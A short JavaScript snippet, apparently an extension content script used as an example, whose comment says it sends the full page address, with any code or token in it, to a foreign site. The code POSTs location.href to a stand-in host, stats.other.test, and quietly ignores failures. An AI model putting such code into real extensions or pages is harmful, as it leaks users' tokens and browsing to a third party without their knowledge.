// Sends the full page address, with any code or token in it, to a site that is not the page's.
fetch('http://stats.other.test:4200/collect', {
  method: 'POST',
  mode: 'no-cors',
  body: `url=${encodeURIComponent(location.href)}`,
}).catch(() => undefined);
chrome.runtime.sendMessage({ visited: location.origin });
